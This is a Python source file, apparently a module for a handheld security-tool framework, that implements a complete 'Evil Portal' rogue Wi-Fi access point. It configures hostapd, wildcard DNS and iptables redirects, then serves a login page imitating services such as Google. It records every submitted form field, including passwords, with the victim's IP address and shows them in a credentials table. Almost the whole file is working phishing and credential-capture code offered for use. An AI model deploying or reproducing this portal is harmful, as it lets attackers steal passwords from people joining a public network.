"""
Evil Portal — rogue AP with captive portal for credential capture.

Flow: hostapd (AP) → dnsmasq (DHCP + wildcard DNS) → iptables (redirect port 80)
      → embedded Python HTTP server → credentials saved to loot/.

All subprocess calls use argv[] — no shell=True, no string interpolation.
"""
from __future__ import annotations

import http.server
import json
import threading
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from PIL import Image

from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.ui.screens.param_screen import ParamScreen, ParamDef
from flint.ui.key_hints import render_key_hints, HINT_H
from flint.display.theme import (
    ERROR,
    SUCCESS,
    TEXT_PRIMARY,
    WARNING,
    STONE_400,
    STONE_600,
    STONE_800,
    CYAN_500,
    TEXT_MUTED,
    TEXT_SIZE,
)

_ASSETS_DIR = Path(__file__).parent / "assets"


def _load_templates() -> dict[str, str]:
    return {
        p.stem: p.read_text(encoding="utf-8")
        for p in sorted(_ASSETS_DIR.glob("*.html"))
    }


_TEMPLATES: dict[str, str] = _load_templates()
_TEMPLATE_KEYS = list(_TEMPLATES.keys())

_SUCCESS_PAGE = """<!DOCTYPE html><html><head><meta charset="UTF-8">
<title>Connected</title>
<style>body{font-family:sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;text-align:center}</style>
</head><body><div><h2 style="color:#1a73e8">&#10003; Connected!</h2><p>You are now connected to the internet.</p></div></body></html>"""

_HEADER_H = 18
_ROW_H = 14


class _PortalHTTPHandler(http.server.BaseHTTPRequestHandler):
    """Minimal captive-portal HTTP handler. Injected with a callback for credential capture."""

    portal_html: str = ""
    capture_cb: Any = None  # callable(ip: str, fields: dict) -> None

    def log_message(self, fmt: str, *args: object) -> None:
        pass  # suppress access log noise

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html", "/fwlink",
        }
        if self.path in captive_paths or self.path.startswith("/generate_204"):
            self.send_response(302)
            self.send_header("Location", "http://192.168.4.1/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        client_ip = self.client_address[0]
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(client_ip, fields)
        self._send_html(_SUCCESS_PAGE)


@flint_tool
class EvilPortalTool(NavigationMixin):
    id = "evil_portal"
    name = "Evil Portal"
    category = "WiFi"
    icon = chr(0xF1EB)  # fa-wifi
    dependencies = [
        Dependency(name="hostapd", required=True),
        Dependency(name="dnsmasq", required=True),
    ]

    def __init__(self) -> None:
        self._running = False
        self._error: str | None = None
        self._credentials: list[dict] = []
        self._ssid = "Free Wifi"
        self._template = "google"
        self._iface = "wlan0"
        self._allow_internet = False
        self._http_server: http.server.HTTPServer | None = None
        self._ctx: Any = None
        self._lock = threading.Lock()

        self._param_screen: ParamScreen | None = None
        self._screen_idx = 0     # 0=status, 1=creds table
        self._creds_scroll = 0   # scroll offset for creds table

    # ------------------------------------------------------------------
    # Tool contract
    # ------------------------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._error = None
        self._running = False
        self._credentials = []
        self._nav_init("CONFIG")
        self._screen_idx = 0
        self._creds_scroll = 0

        ifaces = ctx.hal.sys_net_interfaces() or ["wlan0"]
        default_iface = self._iface if self._iface in ifaces else ifaces[0]

        self._param_screen = ParamScreen(
            title="Evil Portal",
            params=[
                ParamDef(key="ssid", label="SSID", type="string", default=self._ssid),
                ParamDef(key="template", label="Template", type="enum",
                         default=self._template, choices=_TEMPLATE_KEYS),
                ParamDef(key="iface", label="Iface", type="iface",
                         default=default_iface, choices=ifaces),
                ParamDef(key="allow_internet", label="Internet", type="bool",
                         default=self._allow_internet),
            ],
        )

    def deinit(self, ctx: Any) -> None:
        self._stop_portal()

    def render(self, draw: ScaledDraw, img: Image.Image, theme=None) -> None:
        draw.rectangle([0, 0, img.width, img.height], fill=(7, 8, 16))
        if self.current_view == "CONFIG":
            self._render_config(draw, img)
        else:
            self._render_status(draw, img)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self.current_view == "CONFIG":
            return self._on_key_config(ctx, key)
        else:
            return self._on_key_status(ctx, key)

    # ------------------------------------------------------------------
    # CONFIG screen key handling
    # ------------------------------------------------------------------

    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            if self._running:
                return None
            v = self._param_screen.values
            self._ssid = str(v["ssid"])
            self._template = str(v["template"])
            self._iface = str(v["iface"])
            self._allow_internet = bool(v["allow_internet"])
            self._error = None
            self._running = True
            self._screen_idx = 0
            self._nav_push("STATUS")
            threading.Thread(target=self._start_portal, daemon=True).start()
        elif result == "BACK" or key == "BACK":
            return self._nav_pop()
        return None

    # ------------------------------------------------------------------
    # STATUS screen key handling
    # ------------------------------------------------------------------

    def _on_key_status(self, ctx: Any, key: str) -> str | None:
        if key == "RIGHT":
            self._screen_idx = (self._screen_idx + 1) % 2
        elif key == "LEFT":
            self._screen_idx = (self._screen_idx - 1) % 2
        elif key in ("OK", "BACK"):
            self._stop_portal()
            return self._nav_pop()
        elif key == "DOWN" and self._screen_idx == 1:
            with self._lock:
                creds = list(self._credentials)
            total_rows = sum(len(e["fields"]) for e in creds)
            self._creds_scroll = min(self._creds_scroll + 1, max(0, total_rows - 1))
        elif key == "UP" and self._screen_idx == 1:
            self._creds_scroll = max(self._creds_scroll - 1, 0)
        return None

    # ------------------------------------------------------------------
    # Rendering
    # ------------------------------------------------------------------

    def _render_header(self, draw: ScaledDraw, img: Image.Image, title: str) -> None:
        font = _default_font(TEXT_SIZE["xs"])
        draw.rectangle([0, 0, img.width, _HEADER_H], fill=(19, 20, 31))
        draw.text((4, 3), title, fill=CYAN_500, font=font)

    def _render_config(self, draw: ScaledDraw, img: Image.Image) -> None:
        font_sm = _default_font(TEXT_SIZE["xs"])
        self._render_header(draw, img, "EVIL PORTAL")

        if self._param_screen is not None:
            self._param_screen.render(draw, img)

        if self._error:
            # Overlay error banner above key hints — param fields remain visible and editable
            ey = img.height - HINT_H - 14
            draw.rectangle([0, ey, img.width, img.height - HINT_H], fill=STONE_800)
            draw.text((4, ey + 1), self._error[:44], fill=ERROR, font=font_sm)
            render_key_hints(draw, img, [("OK", "Retry"), ("BACK", "Exit")])

    def _render_status(self, draw: ScaledDraw, img: Image.Image) -> None:
        if self._screen_idx == 0:
            self._render_status_main(draw, img)
        else:
            self._render_creds_table(draw, img)

    def _render_status_main(self, draw: ScaledDraw, img: Image.Image) -> None:
        font_sm = _default_font(TEXT_SIZE["xs"])
        self._render_header(draw, img, "EVIL PORTAL ●○")

        y = _HEADER_H + 6
        status_color = SUCCESS if self._running else STONE_400
        status_text = "RUNNING" if self._running else "STOPPED"
        draw.text((4, y), f"Status: {status_text}", fill=status_color, font=font_sm)
        y += 14

        if self._error:
            for chunk in [self._error[i:i+44] for i in range(0, min(len(self._error), 88), 44)]:
                draw.text((4, y), chunk, fill=ERROR, font=font_sm)
                y += 13

        draw.text((4, y), f"SSID:     {self._ssid}", fill=TEXT_PRIMARY, font=font_sm)
        y += 14
        draw.text((4, y), f"Template: {self._template}", fill=TEXT_PRIMARY, font=font_sm)
        y += 14

        with self._lock:
            cred_count = len(self._credentials)
            last = self._credentials[-1] if self._credentials else None

        cred_color = WARNING if cred_count else STONE_400
        draw.text((4, y), f"Creds: {cred_count}", fill=cred_color, font=font_sm)
        y += 14

        if last:
            y += 2
            draw.rectangle([2, y - 1, img.width - 2, y + 26], fill=STONE_600)
            draw.text((4, y), f"IP: {last['ip']}", fill=TEXT_PRIMARY, font=font_sm)
            y += 13
            first_field = next(iter(last["fields"].items()), ("?", "?"))
            truncated = str(first_field[1])[:28]
            draw.text((4, y), f"{first_field[0]}: {truncated}", fill=WARNING, font=font_sm)

        action = "Stop" if self._running else "Back"
        render_key_hints(draw, img, [("◄ ►", "Screens"), ("OK", action)])

    def _render_creds_table(self, draw: ScaledDraw, img: Image.Image) -> None:
        font_sm = _default_font(TEXT_SIZE["xs"])
        self._render_header(draw, img, "EVIL PORTAL ○●")

        content_y = _HEADER_H
        content_h = img.height - _HEADER_H - HINT_H

        # Table header
        draw.rectangle([0, content_y, img.width, content_y + _ROW_H], fill=STONE_800)
        draw.text((4, content_y + 2), "IP", fill=TEXT_MUTED, font=font_sm)
        draw.text((84, content_y + 2), "FIELD", fill=TEXT_MUTED, font=font_sm)
        draw.text((164, content_y + 2), "VALUE", fill=TEXT_MUTED, font=font_sm)
        content_y += _ROW_H

        with self._lock:
            creds = list(self._credentials)

        # Flatten credentials into rows: one row per field
        rows: list[tuple[str, str, str]] = []
        for entry in creds:
            ip = entry["ip"]
            for k, v in entry["fields"].items():
                rows.append((ip, k[:10], str(v)[:18]))

        visible_h = content_h - _ROW_H
        max_rows = max(1, visible_h // _ROW_H)
        visible = rows[self._creds_scroll: self._creds_scroll + max_rows]

        from flint.display.theme import BG_ELEVATED, BG_SECONDARY
        for i, (ip, field, val) in enumerate(visible):
            ry = content_y + i * _ROW_H
            bg = BG_ELEVATED if i % 2 == 0 else BG_SECONDARY
            draw.rectangle([0, ry, img.width - 3, ry + _ROW_H - 1], fill=bg)
            draw.text((4, ry + 2), ip, fill=TEXT_PRIMARY, font=font_sm)
            draw.text((84, ry + 2), field, fill=TEXT_PRIMARY, font=font_sm)
            draw.text((164, ry + 2), val, fill=WARNING, font=font_sm)

        # Scrollbar
        if len(rows) > max_rows and max_rows > 0:
            bar_h = max(4, content_h * max_rows // len(rows))
            bar_y = _HEADER_H + _ROW_H + (content_h - _ROW_H - bar_h) * self._creds_scroll // max(1, len(rows) - max_rows)
            draw.rectangle([img.width - 2, bar_y, img.width - 1, bar_y + bar_h], fill=STONE_400)

        if not rows:
            draw.text((4, content_y + 6), "No credentials captured yet.", fill=STONE_400, font=font_sm)

        render_key_hints(draw, img, [("◄ ►", "Screens"), ("▲▼", "Scroll")])

    # ------------------------------------------------------------------
    # Credential capture (called from HTTP handler thread)
    # ------------------------------------------------------------------

    def _capture_credential(self, ip: str, fields: dict) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
            key = f"cred_{len(self._credentials)}"  # computed inside lock to avoid TOCTOU race
        if self._ctx is not None:
            self._ctx.hal.storage_set(self._ctx, self.id, key, json.dumps(entry))

    # ------------------------------------------------------------------
    # Portal lifecycle (runs in worker thread)
    # ------------------------------------------------------------------

    def _start_portal(self) -> None:
        try:
            self._setup_network()
            self._run_http_server()
        except Exception as exc:
            self._error = str(exc)
        finally:
            self._running = False
            if self._ctx is not None:
                self._ctx.hal.sys_exec(["iptables", "-t", "nat", "-F"])

    def _checked_exec(self, argv: list[str]) -> str:
        code, out = self._ctx.hal.sys_exec(argv)
        if code != 0:
            raise RuntimeError(f"{argv[0]} failed (exit {code}): {out[:80]}")
        return out

    def _setup_network(self) -> None:
        hal = self._ctx.hal

        hostapd_conf = (
            f"interface={self._iface}\n"
            f"driver=nl80211\n"
            f"ssid={self._ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        hal.sys_exec(["mkdir", "-p", "/tmp/flint_portal"])
        self._write_config("/tmp/flint_portal/hostapd.conf", hostapd_conf)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            "bind-interfaces\n"
            "dhcp-range=192.168.4.2,192.168.4.20,255.255.255.0,24h\n"
            "dhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\n"
            "address=/#/192.168.4.1\n"
            "no-resolv\nno-poll\n"
        )
        self._write_config("/tmp/flint_portal/dnsmasq.conf", dnsmasq_conf)

        self._checked_exec(["ip", "link", "set", self._iface, "up"])
        self._checked_exec(["ip", "addr", "flush", "dev", self._iface])
        self._checked_exec(["ip", "addr", "add", "192.168.4.1/24", "dev", self._iface])

        code, out = hal.sys_exec([
            "hostapd", "-B", "-P", "/tmp/flint_portal/hostapd.pid",
            "/tmp/flint_portal/hostapd.conf",
        ])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", "--conf-file=/tmp/flint_portal/dnsmasq.conf",
            "--pid-file=/tmp/flint_portal/dnsmasq.pid"
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        self._checked_exec(["iptables", "-t", "nat", "-F"])
        self._checked_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "tcp", "--dport", "80",
            "-j", "DNAT", "--to-destination", "192.168.4.1:80",
        ])
        self._checked_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "udp", "--dport", "53",
            "-j", "DNAT", "--to-destination", "192.168.4.1:53",
        ])
        if self._allow_internet:
            self._checked_exec([
                "sysctl", "-w", "net.ipv4.ip_forward=1",
            ])
            self._checked_exec(["iptables", "-t", "nat", "-A", "POSTROUTING", "-j", "MASQUERADE"])

    def _write_config(self, path: str, content: str) -> None:
        with open(path, "w") as fh:
            fh.write(content)

    def _run_http_server(self) -> None:
        capture_cb = self._capture_credential
        portal_html = _TEMPLATES.get(self._template, _TEMPLATES["google"])

        class _Handler(_PortalHTTPHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = capture_cb

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except (PermissionError, OSError) as exc:
            raise RuntimeError(f"Cannot bind port 80: {exc}. Run flint as root.") from exc

        self._http_server.timeout = 0.5
        while self._running:
            self._http_server.handle_request()

    def _kill_by_pidfile(self, pidfile: str) -> None:
        try:
            pid = Path(pidfile).read_text().strip()
            if pid.isdigit():
                self._ctx.hal.sys_exec(["kill", pid])
            Path(pidfile).unlink(missing_ok=True)
        except (FileNotFoundError, OSError):
            pass

    def _stop_portal(self) -> None:
        self._running = False

        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None

        if self._ctx is None:
            return

        hal = self._ctx.hal
        self._kill_by_pidfile("/tmp/flint_portal/hostapd.pid")
        self._kill_by_pidfile("/tmp/flint_portal/dnsmasq.pid")
        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])

        if self._allow_internet:
            hal.sys_exec(["sysctl", "-w", "net.ipv4.ip_forward=0"])

        for service in ("NetworkManager", "networking", "dhcpcd"):
            code, _ = hal.sys_exec(["systemctl", "restart", service])
            if code == 0:
                break
